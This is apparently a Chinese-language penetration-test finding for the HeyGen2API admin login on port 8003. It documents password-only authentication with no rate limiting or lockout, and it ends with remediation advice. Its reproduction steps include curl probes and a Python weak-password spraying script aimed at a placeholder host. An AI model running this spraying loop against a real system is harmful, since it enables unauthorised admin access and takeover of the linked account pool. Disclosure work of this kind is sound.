# HeyGen2API :8003 /admin/api/login 单因子口令登录零限速零锁定

## 0. 一句话
`/admin/api/login` 只接受一个 `password` 字段，无用户名、无二次因子、无验证码；口令错误恒 `401/35B {"detail":"Invalid admin password"}`。连续 26 组弱口令 33 秒内打完，26/26 均为 401/35B，单发 0.019–0.040s，无 429、无 `Retry-After`/`X-RateLimit-*`、无渐进延迟 —— 可在线高速喷洒口令。该后台是 HeyGen 账号池（38 个可用账号）与 magic-link 批量注入面的唯一入口，口令一旦命中即全量接管。

## 1. 前置条件
- `http://<host>:8003`（HeyGen2API v0.2.0，FastAPI 风格；`/admin` 管理 SPA）。
- 零 Cookie；`curl -sS --noproxy '*'` 直连（走代理会改写响应/得到假阴性）。
- 只用针对该目标环境的弱口令字典，单入口总请求 ≤50 发，串行。

## 2. 复现步骤

### 步骤 0：确认 DTO 只有 password
```bash
T='http://<host>:8003'
curl -sS --noproxy '*' -X POST "$T/admin/api/login" -H 'Content-Type: application/json' \
  --data-binary '{}' -w '\n[http=%{http_code} %{size_download}B]\n'
```
期望 `422` / 91B，校验错误里只出现 `LoginBody.password` → 单因子。

### 步骤 1：错误口令基线 + 响应头检查
```bash
curl -sS --noproxy '*' -D hdr.txt -X POST "$T/admin/api/login" \
  -H 'Content-Type: application/json' --data-binary '{"password":"zz_wrong_9f3a"}' \
  -w '\n[http=%{http_code} %{size_download}B %{time_total}s]\n'
grep -iE 'retry-after|x-ratelimit|set-cookie|captcha' hdr.txt
```
期望 `401` / 35B / `{"detail":"Invalid admin password"}`；响应头无 `Retry-After`、无 `X-RateLimit-*`、无 `Set-Cookie`。

### 步骤 2：方法面确认
```bash
curl -sS --noproxy '*' -X OPTIONS "$T/admin/api/login" -D - -o /dev/null
```
期望 `405` + `allow: POST`。

### 步骤 3（主判据）：串行弱口令喷洒计时
```bash
python3 - <<'PY'
import http.client, json, time
HOST, PORT = '<host>', 8003
creds = ['admin','admin123','123456','password','heygen','heygen123','admin888','root','test']  # 现场补足 26 组
for p in creds:
    t0=time.time()
    c=http.client.HTTPConnection(HOST, PORT, timeout=8)
    c.request('POST','/admin/api/login',json.dumps({'password':p}),{'Content-Type':'application/json'})
    r=c.getresponse(); b=r.read(); dt=time.time()-t0
    print(r.status, len(b), round(dt,3), p)
    c.close(); time.sleep(0.3)
PY
```
判据：26/26 均 `401` / 35B，单发 0.019–0.040s，无 429、响应时间不随次数上升；整轮约 33s → 零限速零锁定成立。

## 3. 判据（同时成立）
1. `{}` → 422，DTO 只有 `password`（单因子）；
2. 错口令恒 401/35B，无任何限速/锁定/CAPTCHA 响应头；
3. 连续 ≥20 发在 30–40s 内完成，全部 401，无 429、无时延增长。

## 4. 影响
后台是 HeyGen 账号池（38 个可用账号）与 magic-link 批量注入面的唯一入口；口令命中即可读取/调度账号池、批量注入登录链接（接管下游账号）。单因子 + 零限速 + 快速恒定响应（非慢哈希）使在线爆破成本接近离线字典。

## 5. 常见失败原因
- 429 / `Retry-After` 出现：目标已加限速，按响应窗口降速，不要硬打。
- 401 但 body 变成 422/其他长度：DTO 变化（可能新增 username 字段），先重跑步骤 0。
- 所有请求都 000/超时：走代理或端口不可达；`--noproxy '*'` 直连确认。
- 单发时延 >100ms 且随次数上升：存在渐进延迟（bcrypt/队列），改用时延差分判断，不要按零限速定级。
- 口令命中返回 200 但无 Set-Cookie：会话可能在响应体 token 里，按 body 取。

## 6. 修复建议
改为用户名+口令双因子（或至少强口令 + 账户锁定），加 IP/账户双维度限速与指数退避，错误响应统一延迟；管理面不应暴露在公网明文端口。